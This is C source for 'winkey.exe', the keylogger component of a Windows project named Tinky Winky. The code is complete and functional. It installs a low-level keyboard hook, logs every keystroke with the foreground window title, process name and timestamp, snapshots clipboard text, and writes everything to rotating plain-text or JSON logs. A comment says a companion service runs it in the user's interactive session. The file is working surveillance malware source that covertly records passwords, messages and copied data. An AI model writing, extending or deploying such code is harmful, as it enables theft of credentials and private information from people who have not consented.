/* Tinky Winky - winkey.exe
 *
 * Low level keyboard hook. Runs inside the interactive session (svc.exe makes
 * sure of that) and appends every keystroke to a log together with the
 * foreground window, its process and a locale-formatted timestamp.
 *
 * The hook callback runs under a hard deadline - Windows silently uninstalls a
 * low level hook that takes too long - so it does no disk I/O (blocks are queued
 * in memory and written by the timer) and refreshes the foreground context only
 * when the foreground window changes.
 */
#include "config.h"

#include <strsafe.h>

#include <stdio.h>
#include <string.h>

#define QUEUE_SLOTS   4
#define BUFFER_CHARS  2048
#define TIMER_FLUSH   1
#define TIMER_RELOAD  2

/* Upper bound on one clipboard snapshot, so a large copy cannot exhaust
 * memory or push the log far past max_size_kb. */
#define CLIPBOARD_MAX_CHARS 16384u

typedef struct {
    wchar_t    text[BUFFER_CHARS];
    size_t     len;
    DWORD      pid;
    SYSTEMTIME when;
    wchar_t    title[TINKY_NAME * 2];
    wchar_t    process[TINKY_NAME];
} block;

typedef struct {
    HWND    hwnd;
    DWORD   pid;
    DWORD   thread;
    BOOL    known;
    BOOL    muted;
    wchar_t title[TINKY_NAME * 2];
    wchar_t process[TINKY_NAME];
    wchar_t user[TINKY_NAME];
} context;

typedef enum {
    KEY_MODIFIER,   /* [SHIFT] and friends: logged only with capture_modifiers */
    KEY_LABEL       /* [ENTER], [TAB], ...: always logged */
} key_kind;

typedef struct {
    key_kind       kind;
    UINT           vk;
    const wchar_t *name;
} key_entry;

static tinky_config g_cfg;
static wchar_t      g_dir[TINKY_PATH], g_ini[TINKY_PATH];
static block        g_current, g_queue[QUEUE_SLOTS];
static int          g_head, g_count;
static context      g_ctx;
static DWORD        g_last_input;
static HWND         g_window;
static HHOOK        g_hook;
static HANDLE       g_stop;
static FILETIME     g_stamp;
static BOOL         g_verbose;

static void refresh_context(HWND foreground);
static void flush_current(void);

/* ------------------------------------------------------------------- log -- */

/* Rotates the log through .1, .2 and .3; .3 is deleted as the oldest archive. */
static void rotate_if_needed(void) {
    HANDLE        file;
    LARGE_INTEGER size;
    wchar_t       archive1[TINKY_PATH];
    wchar_t       archive2[TINKY_PATH];
    wchar_t       archive3[TINKY_PATH];

    if (g_cfg.max_kb == 0) {
        return;
    }
    file = CreateFileW(g_cfg.path, FILE_READ_ATTRIBUTES,
                       FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                       NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return;
    }
    if (!GetFileSizeEx(file, &size) || size.QuadPart < (LONGLONG)g_cfg.max_kb * 1024) {
        (void)CloseHandle(file);
        return;
    }
    (void)CloseHandle(file);

    (void)StringCchPrintfW(archive1, TINKY_PATH, L"%s.1", g_cfg.path);
    (void)StringCchPrintfW(archive2, TINKY_PATH, L"%s.2", g_cfg.path);
    (void)StringCchPrintfW(archive3, TINKY_PATH, L"%s.3", g_cfg.path);

    (void)DeleteFileW(archive3);
    (void)MoveFileExW(archive2, archive3,
                      MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH);
    (void)MoveFileExW(archive1, archive2,
                      MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH);
    (void)MoveFileExW(g_cfg.path, archive1,
                      MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH);
}

/* Writes one JSON object per record. Values are written piecewise so even a
 * capped clipboard snapshot cannot overflow a fixed buffer. */
static void write_json_record(const SYSTEMTIME *when, const wchar_t *type,
                              const wchar_t *title, const wchar_t *process,
                              DWORD pid, const wchar_t *text) {
    wchar_t stamp[64], head[TINKY_PATH];

    json_timestamp(stamp, ARRAYSIZE(stamp), when);
    (void)StringCchPrintfW(head, ARRAYSIZE(head),
                           L"{\"ts\":\"%s\",\"type\":\"%s\",\"title\":", stamp, type);
    (void)append_text(g_cfg.path, head);
    (void)append_json_string(g_cfg.path, title);
    (void)append_text(g_cfg.path, L",\"process\":");
    (void)append_json_string(g_cfg.path, process);
    (void)StringCchPrintfW(head, ARRAYSIZE(head), L",\"pid\":%lu,\"text\":",
                           (unsigned long)pid);
    (void)append_text(g_cfg.path, head);
    (void)append_json_string(g_cfg.path, text);
    (void)append_text(g_cfg.path, L"}\r\n");
}

/* Writes one block: header, keystrokes, newline.
 * This is the only place the keylogger touches the disk.
 */
static void write_block(const block *item) {
    wchar_t header[TINKY_PATH];
    wchar_t date[64], time[64];

    rotate_if_needed();
    if (g_cfg.json_output) {
        write_json_record(&item->when, L"keys", item->title, item->process,
                          item->pid, item->text);
        return;
    }

    (void)GetDateFormatEx(LOCALE_NAME_USER_DEFAULT, 0, &item->when, NULL, date, 64, NULL);
    (void)GetTimeFormatEx(LOCALE_NAME_USER_DEFAULT, 0, &item->when, NULL, time, 64);

    if (item->process[0] != L'\0') {
        (void)StringCchPrintfW(header, TINKY_PATH, L"[%s %s] - '%s' (%s, pid %lu)\r\n",
                               date, time, item->title, item->process,
                               (unsigned long)item->pid);
    } else {
        (void)StringCchPrintfW(header, TINKY_PATH, L"[%s %s] - '%s' (pid %lu)\r\n",
                               date, time, item->title, (unsigned long)item->pid);
    }

    (void)append_text(g_cfg.path, header);
    (void)append_text(g_cfg.path, item->text);
    (void)append_text(g_cfg.path, L"\r\n");
}

/* Writes a clipboard snapshot with the same foreground context and timestamp
 * header as keyboard blocks. The format is intentionally synchronous: closing
 * and flushing the file makes the text available to readers immediately.
 */
static void write_clipboard(const wchar_t *text, int chars) {
    wchar_t header[TINKY_PATH];
    wchar_t date[64], time[64];
    SYSTEMTIME when;
    HWND foreground;
    int        bytes;
    char      *utf8;
    HANDLE     file;
    DWORD      written;
    static const char prefix[] = "[CLIPBOARD]: ";
    static const char newline[] = "\r\n";

    if (text == NULL || chars <= 0) {
        return;
    }
    foreground = GetForegroundWindow();
    flush_current();               /* pending keys belong to the old window */
    refresh_context(foreground);
    if (g_ctx.muted) {
        return;
    }
    GetLocalTime(&when);
    rotate_if_needed();

    if (g_cfg.json_output) {
        wchar_t *copy = (wchar_t *)HeapAlloc(GetProcessHeap(), 0,
                                             ((SIZE_T)chars + 1) * sizeof(wchar_t));
        if (copy != NULL) {
            memcpy(copy, text, (SIZE_T)chars * sizeof(wchar_t));
            copy[chars] = L'\0';
            write_json_record(&when, L"clipboard", g_ctx.title, g_ctx.process,
                              g_ctx.pid, copy);
            (void)HeapFree(GetProcessHeap(), 0, copy);
        }
        return;
    }

    (void)GetDateFormatEx(LOCALE_NAME_USER_DEFAULT, 0, &when, NULL, date, 64, NULL);
    (void)GetTimeFormatEx(LOCALE_NAME_USER_DEFAULT, 0, &when, NULL, time, 64);

    if (g_ctx.process[0] != L'\0') {
        (void)StringCchPrintfW(header, TINKY_PATH, L"[%s %s] - '%s' (%s, pid %lu)\r\n",
                               date, time, g_ctx.title, g_ctx.process,
                               (unsigned long)g_ctx.pid);
    } else {
        (void)StringCchPrintfW(header, TINKY_PATH, L"[%s %s] - '%s' (pid %lu)\r\n",
                               date, time, g_ctx.title, (unsigned long)g_ctx.pid);
    }
    (void)append_text(g_cfg.path, header);

    bytes = WideCharToMultiByte(CP_UTF8, 0, text, chars, NULL, 0, NULL, NULL);
    if (bytes <= 0) {
        return;
    }
    utf8 = (char *)HeapAlloc(GetProcessHeap(), 0, (SIZE_T)bytes);
    if (utf8 == NULL) {
        return;
    }
    (void)WideCharToMultiByte(CP_UTF8, 0, text, chars, utf8, bytes, NULL, NULL);
    file = CreateFileW(g_cfg.path, FILE_APPEND_DATA,
                       FILE_SHARE_READ | FILE_SHARE_WRITE,
                       NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file != INVALID_HANDLE_VALUE) {
        (void)WriteFile(file, prefix, (DWORD)(sizeof(prefix) - 1), &written, NULL);
        (void)WriteFile(file, utf8, (DWORD)bytes, &written, NULL);
        (void)WriteFile(file, newline, (DWORD)(sizeof(newline) - 1), &written, NULL);
        (void)FlushFileBuffers(file);
        (void)CloseHandle(file);
    }
    (void)HeapFree(GetProcessHeap(), 0, utf8);
}

/* Queues the in-memory block together with its context. Memory only,
 * so it is safe to call from the hook.
 */
static void flush_current(void) {
    block *slot;

    if (g_current.len == 0) {
        return;
    }
    if (g_count == QUEUE_SLOTS) {
        /* Never write from the hook: dropping the oldest block is far cheaper
         * than losing the hook for the rest of the session. */
        g_head = (g_head + 1) % QUEUE_SLOTS;
        g_count--;
    }

    slot = &g_queue[(g_head + g_count) % QUEUE_SLOTS];
    slot->len = g_current.len;
    memcpy(slot->text, g_current.text, (slot->len + 1) * sizeof(wchar_t));
    slot->pid = g_ctx.pid;
    GetLocalTime(&slot->when);
    (void)StringCchCopyW(slot->title, TINKY_NAME * 2, g_ctx.title);
    (void)StringCchCopyW(slot->process, TINKY_NAME, g_ctx.process);
    g_count++;

    g_current.len = 0;
    g_current.text[0] = L'\0';
}

/* Writes every queued block. Timer and shutdown paths only. */
static void write_queue(void) {
    while (g_count > 0) {
        write_block(&g_queue[g_head]);
        g_head = (g_head + 1) % QUEUE_SLOTS;
        g_count--;
    }
}

/* Appends text to the current block, flushing first when it would overflow. */
static void append(const wchar_t *text) {
    size_t add = wcslen(text);
    size_t room;

    if (add == 0) {
        return;
    }
    if (g_current.len + add + 1 > BUFFER_CHARS) {
        flush_current();
    }
    room = (BUFFER_CHARS - 1) - g_current.len;
    if (add > room) {
        add = room;
    }
    memcpy(g_current.text + g_current.len, text, add * sizeof(wchar_t));
    g_current.len += add;
    g_current.text[g_current.len] = L'\0';
    g_last_input = GetTickCount();
}

/* --------------------------------------------------------------- context -- */

/* Replaces control characters so a window title cannot break the log layout. */
static void sanitize(wchar_t *text) {
    for (; *text != L'\0'; text++) {
        if (*text == L'\r' || *text == L'\n' || *text == L'\t') {
            *text = L' ';
        }
    }
}

/* Image name of a process, without its directory. */
static BOOL process_name(DWORD pid, wchar_t *out, DWORD cch) {
    HANDLE   process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    wchar_t  image[TINKY_PATH];
    DWORD    size = TINKY_PATH;
    wchar_t *slash;
    BOOL     ok = FALSE;

    if (process == NULL) {
        return FALSE;
    }
    if (QueryFullProcessImageNameW(process, 0, image, &size)) {
        slash = wcsrchr(image, L'\\');
        ok = SUCCEEDED(StringCchCopyW(out, cch, slash != NULL ? slash + 1 : image));
    }
    (void)CloseHandle(process);
    return ok;
}

/* Account that owns a process. Only called when a user filter is configured. */
static BOOL account_name(DWORD pid, wchar_t *out, DWORD cch) {
    HANDLE      process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE      token;
    ULONG_PTR   info[64];
    DWORD       needed = 0;
    wchar_t     name[TINKY_NAME], domain[TINKY_NAME];
    DWORD       name_len = TINKY_NAME, domain_len = TINKY_NAME;
    SID_NAME_USE kind;
    BOOL        ok = FALSE;

    if (process == NULL) {
        return FALSE;
    }
    if (OpenProcessToken(process, TOKEN_QUERY, &token)) {
        if (GetTokenInformation(token, TokenUser, info, sizeof(info), &needed)) {
            TOKEN_USER *user = (TOKEN_USER *)(void *)info;
            if (LookupAccountSidW(NULL, user->User.Sid, name, &name_len,
                                  domain, &domain_len, &kind)) {
                ok = SUCCEEDED(StringCchCopyW(out, cch, name));
            }
        }
        (void)CloseHandle(token);
    }
    (void)CloseHandle(process);
    return ok;
}

/* Recomputes the foreground window, its process, and whether it is filtered.
 * Expensive, so it only runs when the foreground window changes.
 */
static void refresh_context(HWND foreground) {
    wchar_t title[TINKY_NAME * 2] = L"";
    wchar_t process[TINKY_NAME] = L"";
    wchar_t account[TINKY_NAME] = L"";
    DWORD   pid = 0, thread = 0;

    if (foreground != NULL) {
        thread = GetWindowThreadProcessId(foreground, &pid);
        (void)GetWindowTextW(foreground, title, TINKY_NAME * 2);
        sanitize(title);
    }
    if (pid != 0) {
        (void)process_name(pid, process, TINKY_NAME);
        /* The account is only needed when a user filter is configured, and
         * LookupAccountSid can block for seconds on a domain machine. */
        if (g_cfg.ignore_users[0] != L'\0') {
            (void)account_name(pid, account, TINKY_NAME);
        }
    }

    g_ctx.hwnd = foreground;
    g_ctx.pid = pid;
    g_ctx.thread = thread;
    g_ctx.known = TRUE;
    (void)StringCchCopyW(g_ctx.title, TINKY_NAME * 2, title);
    (void)StringCchCopyW(g_ctx.process, TINKY_NAME, process);
    (void)StringCchCopyW(g_ctx.user, TINKY_NAME, account);
    g_ctx.muted = (process[0] != L'\0' && list_has(g_cfg.ignore_processes, process)) ||
                  (account[0] != L'\0' && list_has(g_cfg.ignore_users, account)) ||
                  !title_allowed(&g_cfg, g_ctx.title);
}

/* TRUE when the foreground window belongs to an ignored process or user.
 * Also the single place that refreshes the cached context.
 */
static BOOL muted(void) {
    HWND foreground = GetForegroundWindow();

    if (foreground != g_ctx.hwnd || !g_ctx.known) {
        flush_current();               /* attribute the block to the old window */
        refresh_context(foreground);
    }
    return g_ctx.muted;
}

/* ------------------------------------------------------------ conversion -- */

/* Converts a key press into text using the foreground thread layout.
 * Returns the number of characters, 0 for none; consumes dead keys.
 */
static int to_text(const KBDLLHOOKSTRUCT *info, HKL layout, wchar_t *out, int cch) {
    BYTE state[256];
    int  produced;

    ZeroMemory(state, sizeof(state));
    if (GetAsyncKeyState(VK_SHIFT) & 0x8000)   state[VK_SHIFT] = 0x80;
    if (GetAsyncKeyState(VK_CONTROL) & 0x8000) state[VK_CONTROL] = 0x80;
    if (GetAsyncKeyState(VK_MENU) & 0x8000)    state[VK_MENU] = 0x80;
    if (GetAsyncKeyState(VK_LWIN) & 0x8000)    state[VK_LWIN] = 0x80;
    if (GetAsyncKeyState(VK_RWIN) & 0x8000)    state[VK_RWIN] = 0x80;
    if (GetAsyncKeyState(VK_CAPITAL) & 0x0001) state[VK_CAPITAL] = 0x01;
    if (GetAsyncKeyState(VK_NUMLOCK) & 0x0001) state[VK_NUMLOCK] = 0x01;

    produced = ToUnicodeEx(info->vkCode, info->scanCode, state, out, cch - 1, 0, layout);
    if (produced < 0) {                    /* dead key: consume it */
        wchar_t sink[8];
        (void)ToUnicodeEx(info->vkCode, info->scanCode, state, sink, 8, 0, layout);
        out[0] = L'\0';
        return 0;
    }
    if (produced <= 0) {
        out[0] = L'\0';
        return 0;
    }
    out[produced] = L'\0';
    return produced;
}

/* Printable character for a key, or its system name for Ctrl/Alt combos. */
static BOOL key_name(const KBDLLHOOKSTRUCT *info, wchar_t *out, DWORD cch) {
    const UINT character = MapVirtualKeyW(info->vkCode, MAPVK_VK_TO_CHAR) & 0x7FFFu;
    LONG       param = (LONG)((info->scanCode & 0xFF) << 16);

    if (character >= 32) {
        out[0] = (wchar_t)character;
        out[1] = L'\0';
        return TRUE;
    }
    if (info->flags & LLKHF_EXTENDED) {
        param |= 0x01000000L;
    }
    return GetKeyNameTextW(param, out, (int)cch) > 0;
}

/* One table describes every key that is logged as a token. Modifiers and
 * named keys share the lookup, so adding a key is a single line here. */
static const key_entry k_keys[] = {
    { KEY_MODIFIER, VK_SHIFT,     L"[SHIFT]"      },
    { KEY_MODIFIER, VK_LSHIFT,    L"[SHIFT]"      },
    { KEY_MODIFIER, VK_RSHIFT,    L"[SHIFT]"      },
    { KEY_MODIFIER, VK_CONTROL,   L"[CTRL]"       },
    { KEY_MODIFIER, VK_LCONTROL,  L"[CTRL]"       },
    { KEY_MODIFIER, VK_RCONTROL,  L"[CTRL]"       },
    { KEY_MODIFIER, VK_MENU,      L"[ALT]"        },
    { KEY_MODIFIER, VK_LMENU,     L"[ALT]"        },
    { KEY_MODIFIER, VK_RMENU,     L"[ALT]"        },
    { KEY_MODIFIER, VK_LWIN,      L"[WIN]"        },
    { KEY_MODIFIER, VK_RWIN,      L"[WIN]"        },
    { KEY_LABEL,    VK_RETURN,    L"[ENTER]"      },
    { KEY_LABEL,    VK_BACK,      L"[BACKSPACE]"  },
    { KEY_LABEL,    VK_TAB,       L"[TAB]"        },
    { KEY_LABEL,    VK_ESCAPE,    L"[ESC]"        },
    { KEY_LABEL,    VK_DELETE,    L"[DELETE]"     },
    { KEY_LABEL,    VK_INSERT,    L"[INSERT]"     },
    { KEY_LABEL,    VK_HOME,      L"[HOME]"       },
    { KEY_LABEL,    VK_END,       L"[END]"        },
    { KEY_LABEL,    VK_PRIOR,     L"[PAGEUP]"     },
    { KEY_LABEL,    VK_NEXT,      L"[PAGEDOWN]"   },
    { KEY_LABEL,    VK_LEFT,      L"[LEFT]"       },
    { KEY_LABEL,    VK_RIGHT,     L"[RIGHT]"      },
    { KEY_LABEL,    VK_UP,        L"[UP]"         },
    { KEY_LABEL,    VK_DOWN,      L"[DOWN]"       },
    { KEY_LABEL,    VK_SNAPSHOT,  L"[PRINTSCREEN]"},
    { KEY_LABEL,    VK_SCROLL,    L"[SCROLLLOCK]" },
    { KEY_LABEL,    VK_PAUSE,     L"[PAUSE]"      },
    { KEY_LABEL,    VK_APPS,      L"[MENU]"       },
    { KEY_LABEL,    VK_CAPITAL,   L"[CAPSLOCK]"   },
    { KEY_LABEL,    VK_NUMLOCK,   L"[NUMLOCK]"    }
};

/* Looks a virtual key up in the token table. */
static const key_entry *find_key(UINT vk) {
    size_t i;

    for (i = 0; i < ARRAYSIZE(k_keys); i++) {
        if (k_keys[i].vk == vk) {
            return &k_keys[i];
        }
    }
    return NULL;
}

/* One key down: classify it, apply the filters, convert it, append it. */
static void handle_key(const KBDLLHOOKSTRUCT *info) {
    wchar_t          text[64];
    wchar_t          name[64];
    const key_entry *entry;
    HKL              layout;
    BOOL             ctrl, alt, win;

    if (info->vkCode == VK_PROCESSKEY) {
        return;                            /* the IME owns this keystroke */
    }
    if (muted()) {
        return;
    }

    entry = find_key(info->vkCode);
    if (entry != NULL) {
        if (entry->kind == KEY_LABEL || g_cfg.capture_modifiers) {
            append(entry->name);
        }
        return;
    }
    if (info->vkCode >= VK_F1 && info->vkCode <= VK_F24) {
        (void)StringCchPrintfW(text, 64, L"[F%u]", info->vkCode - VK_F1 + 1);
        append(text);
        return;
    }

    ctrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
    alt  = (GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
    win  = (GetAsyncKeyState(VK_LWIN) & 0x8000) != 0 ||
           (GetAsyncKeyState(VK_RWIN) & 0x8000) != 0;

    /* AltGr arrives as Ctrl+Alt; let ToUnicode handle it so "@" stays "@". */
    if (ctrl != alt && !win) {
        if (key_name(info, name, 64)) {
            (void)StringCchPrintfW(text, 64, L"[%s+%s]", ctrl ? L"CTRL" : L"ALT", name);
            append(text);
        }
        return;
    }

    layout = GetKeyboardLayout(g_ctx.thread);
    if (layout == NULL) {
        layout = GetKeyboardLayout(0);
    }
    if (to_text(info, layout, text, 64) > 0) {
        append(text);
    }
}

/* ------------------------------------------------------------- windowing -- */

/* WH_KEYBOARD_LL callback. Runs on this thread and must stay cheap:
 * Windows silently removes a hook whose callback takes too long.
 */
static LRESULT CALLBACK keyboard_hook(int code, WPARAM wparam, LPARAM lparam) {
    if (code == HC_ACTION && (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN)) {
        handle_key((const KBDLLHOOKSTRUCT *)(void *)lparam);
    }
    return CallNextHookEx(g_hook, code, wparam, lparam);
}

/* Timer period: half the idle threshold, never below 250 ms. */
static UINT flush_interval(void) {
    const DWORD interval = g_cfg.flush_ms / 2;

    return interval < 250 ? 250 : interval;
}

/* Re-reads tinky.ini when it changed and re-arms the flush timer. */
static void reload(void) {
    WIN32_FILE_ATTRIBUTE_DATA data;

    if (!GetFileAttributesExW(g_ini, GetFileExInfoStandard, &data) ||
        CompareFileTime(&data.ftLastWriteTime, &g_stamp) == 0) {
        return;
    }
    config_load(&g_cfg, g_ini, g_dir);
    g_stamp = data.ftLastWriteTime;
    (void)make_parent(g_cfg.path);
    g_ctx.known = FALSE;                   /* filters may have changed */
    if (g_verbose) {
        console_out(L"configuration reloaded\n");
        (void)fflush(stdout);
    }
    (void)KillTimer(g_window, TIMER_FLUSH);
    (void)SetTimer(g_window, TIMER_FLUSH, flush_interval(), NULL);
}

/* Message-only window: timers, close and destroy.
 * Timers are where blocks are written and the config is reloaded.
 */
static void handle_clipboard(HWND window) {
    HGLOBAL handle;
    LPVOID  locked;
    int     opened;
    int     attempt;

    if (!IsClipboardFormatAvailable(CF_UNICODETEXT)) {
        return;
    }

    opened = FALSE;
    for (attempt = 0; attempt < 3; attempt++) {
        if (OpenClipboard(window)) {
            opened = TRUE;
            break;
        }
        Sleep(10);
    }
    if (!opened) {
        return;
    }

    handle = GetClipboardData(CF_UNICODETEXT);
    if (handle != NULL) {
        locked = GlobalLock(handle);
        if (locked != NULL) {
            const wchar_t *wide = (const wchar_t *)locked;
            SIZE_T available = GlobalSize(handle) / sizeof(wchar_t);
            SIZE_T i;

            /* Stop scanning at the cap, even if the string is unterminated. */
            if (available > CLIPBOARD_MAX_CHARS + 1) {
                available = CLIPBOARD_MAX_CHARS + 1;
            }
            for (i = 0; i < available && wide[i] != L'\0'; i++) {
            }
            if (i > CLIPBOARD_MAX_CHARS) {
                i = CLIPBOARD_MAX_CHARS;
            }
            write_clipboard(wide, (int)i);
        }
        (void)GlobalUnlock(handle);
    }
    (void)CloseClipboard();
}

static LRESULT CALLBACK window_proc(HWND window, UINT message,
                                    WPARAM wparam, LPARAM lparam) {
    UNREFERENCED_PARAMETER(lparam);
    UNREFERENCED_PARAMETER(wparam);

    switch (message) {
    case WM_CLIPBOARDUPDATE:
        handle_clipboard(window);
        return 0;
    case WM_TIMER:
        if (wparam == TIMER_FLUSH) {
            /* A block ends when the user stops typing, not on a fixed period. */
            if (g_current.len > 0 && (GetTickCount() - g_last_input) >= g_cfg.flush_ms) {
                flush_current();
            }
            write_queue();
            return 0;
        }
        if (wparam == TIMER_RELOAD) {
            reload();
            return 0;
        }
        break;
    case WM_CLOSE:
        (void)DestroyWindow(window);
        return 0;
    case WM_DESTROY:
        flush_current();
        write_queue();
        PostQuitMessage(0);
        return 0;
    default:
        break;
    }
    return DefWindowProcW(window, message, wparam, lparam);
}

/* Waits for the service stop event, then asks the window to close. */
static DWORD WINAPI stop_watcher(LPVOID unused) {
    UNREFERENCED_PARAMETER(unused);

    (void)WaitForSingleObject(g_stop, INFINITE);
    if (g_window != NULL) {
        (void)PostMessageW(g_window, WM_CLOSE, 0, 0);
    }
    return 0;
}

/* Ctrl+C, logoff or shutdown: close the window so the buffer is flushed. */
static BOOL WINAPI console_control(DWORD type) {
    if (type == CTRL_C_EVENT || type == CTRL_BREAK_EVENT || type == CTRL_LOGOFF_EVENT ||
        type == CTRL_SHUTDOWN_EVENT) {
        if (g_window != NULL) {
            (void)PostMessageW(g_window, WM_CLOSE, 0, 0);
        }
        return TRUE;
    }
    return FALSE;
}

/* -------------------------------------------------------------- self test -- */

/* Searches a UTF-8 file for a substring. Used by the self test. */
static BOOL contains(const wchar_t *path, const wchar_t *needle) {
    HANDLE        file;
    LARGE_INTEGER size;
    char         *raw;
    wchar_t      *wide;
    DWORD         read = 0;
    int           chars;
    BOOL          found = FALSE;

    file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                       OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return FALSE;
    }
    if (!GetFileSizeEx(file, &size) || size.QuadPart <= 0 || size.QuadPart > 8388608) {
        (void)CloseHandle(file);
        return FALSE;
    }
    raw = (char *)HeapAlloc(GetProcessHeap(), 0, (SIZE_T)size.QuadPart + 1);
    if (raw == NULL) {
        (void)CloseHandle(file);
        return FALSE;
    }
    if (!ReadFile(file, raw, (DWORD)size.QuadPart, &read, NULL)) {
        read = 0;
    }
    raw[read] = '\0';
    (void)CloseHandle(file);

    chars = MultiByteToWideChar(CP_UTF8, 0, raw, (int)read, NULL, 0);
    if (chars > 0) {
        wide = (wchar_t *)HeapAlloc(GetProcessHeap(), 0,
                                    (SIZE_T)(chars + 1) * sizeof(wchar_t));
        if (wide != NULL) {
            (void)MultiByteToWideChar(CP_UTF8, 0, raw, (int)read, wide, chars);
            wide[chars] = L'\0';
            found = wcsstr(wide, needle) != NULL;
            (void)HeapFree(GetProcessHeap(), 0, wide);
        }
    }
    (void)HeapFree(GetProcessHeap(), 0, raw);
    return found;
}

/* Drives the real capture pipeline with synthetic keystrokes and writes to a
 * side file, so it never contaminates the production log. */
/* Runs the real capture pipeline with synthetic keystrokes and checks the log.
 * Writes to `path.selftest` so the production log is never touched.
 */
static int self_test(void) {
    static const UINT keys[] = { 'H', 'E', 'L', 'L', 'O', VK_RETURN, VK_BACK, VK_TAB };
    wchar_t    production[TINKY_PATH];
    size_t     i;
    BOOL       ok;

    (void)StringCchCopyW(production, TINKY_PATH, g_cfg.path);
    (void)StringCchPrintfW(g_cfg.path, TINKY_PATH, L"%s.selftest", production);
    (void)DeleteFileW(g_cfg.path);
    if (!file_exists(g_cfg.path) && !make_parent(g_cfg.path)) {
        (void)StringCchCopyW(g_cfg.path, TINKY_PATH, production);
        console_out(L"self test: FAIL (cannot create the log directory)\n");
        return 1;
    }

    console_out(L"self test: log path %s\n", g_cfg.path);
    for (i = 0; i < ARRAYSIZE(keys); i++) {
        KBDLLHOOKSTRUCT event;
        ZeroMemory(&event, sizeof(event));
        event.vkCode = keys[i];
        event.scanCode = MapVirtualKeyW(keys[i], MAPVK_VK_TO_VSC);
        event.time = GetTickCount();
        handle_key(&event);
    }
    flush_current();
    write_queue();

    ok = contains(g_cfg.path, L"hello[ENTER][BACKSPACE][TAB]");
    if (ok && g_cfg.json_output) {
        ok = contains(g_cfg.path, L"\"type\":\"keys\"") &&
             contains(g_cfg.path, L"\"text\":\"hello[ENTER][BACKSPACE][TAB]\"");
    }
    if (ok) {
        console_out(L"self test: PASS (context, conversion, buffering and log format)\n");
        (void)DeleteFileW(g_cfg.path);
    } else {
        console_out(L"self test: FAIL (expected 'hello[ENTER][BACKSPACE][TAB]')\n");
    }
    (void)StringCchCopyW(g_cfg.path, TINKY_PATH, production);
    return ok ? 0 : 1;
}

/* -------------------------------------------------------------- entry -- */

/* Entry point: parse arguments, enforce a single instance, install the hook. */
int wmain(int argc, wchar_t **argv) {
    WNDCLASSEXW wc;
    MSG         message;
    HANDLE      mutex, watcher;
    int         i;
    BOOL        run_self_test = FALSE;

    if (!module_dir(NULL, g_dir, TINKY_PATH)) {
        return 1;
    }
    (void)path_join(g_ini, TINKY_PATH, g_dir, TINKY_INI);

    for (i = 1; i < argc; i++) {
        if (_wcsicmp(argv[i], L"--config") == 0 && (i + 1) < argc) {
            (void)StringCchCopyW(g_ini, TINKY_PATH, argv[++i]);
        } else if (_wcsicmp(argv[i], L"--verbose") == 0) {
            g_verbose = TRUE;
        } else if (_wcsicmp(argv[i], L"--self-test") == 0) {
            run_self_test = TRUE;
        }
    }
    config_load(&g_cfg, g_ini, g_dir);

    if (run_self_test) {
        return self_test();
    }

    mutex = CreateMutexW(NULL, TRUE, TINKY_MUTEX);
    if (mutex == NULL) {
        return 1;
    }
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        (void)CloseHandle(mutex);
        return 0;
    }
    (void)make_parent(g_cfg.path);

    ZeroMemory(&wc, sizeof(wc));
    wc.cbSize        = sizeof(wc);
    wc.lpfnWndProc   = window_proc;
    wc.hInstance     = GetModuleHandleW(NULL);
    wc.lpszClassName = L"TinkyWinkyWindow";
    if (!RegisterClassExW(&wc)) {
        (void)CloseHandle(mutex);
        return 1;
    }

    g_window = CreateWindowExW(0, L"TinkyWinkyWindow", L"Tinky Winky", 0, 0, 0, 0, 0,
                               HWND_MESSAGE, NULL, wc.hInstance, NULL);
    if (g_window == NULL) {
        (void)CloseHandle(mutex);
        return 1;
    }
    (void)AddClipboardFormatListener(g_window);
    (void)SetConsoleCtrlHandler(console_control, TRUE);

    g_stop = CreateEventW(NULL, TRUE, FALSE, TINKY_STOP);
    if (g_stop != NULL) {
        watcher = CreateThread(NULL, 0, stop_watcher, NULL, 0, NULL);
        if (watcher != NULL) {
            (void)CloseHandle(watcher);
        }
    }
    {
        WIN32_FILE_ATTRIBUTE_DATA data;
        if (GetFileAttributesExW(g_ini, GetFileExInfoStandard, &data)) {
            g_stamp = data.ftLastWriteTime;
        }
    }

    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, keyboard_hook, wc.hInstance, 0);
    if (g_hook == NULL) {
        (void)RemoveClipboardFormatListener(g_window);
        (void)DestroyWindow(g_window);
        (void)CloseHandle(mutex);
        return 1;
    }

    (void)SetTimer(g_window, TIMER_FLUSH, flush_interval(), NULL);
    (void)SetTimer(g_window, TIMER_RELOAD, 5000, NULL);

    while (GetMessageW(&message, NULL, 0, 0) > 0) {
        (void)TranslateMessage(&message);
        (void)DispatchMessageW(&message);
    }

    (void)RemoveClipboardFormatListener(g_window);
    (void)UnhookWindowsHookEx(g_hook);
    flush_current();
    write_queue();
    (void)CloseHandle(mutex);
    return 0;
}




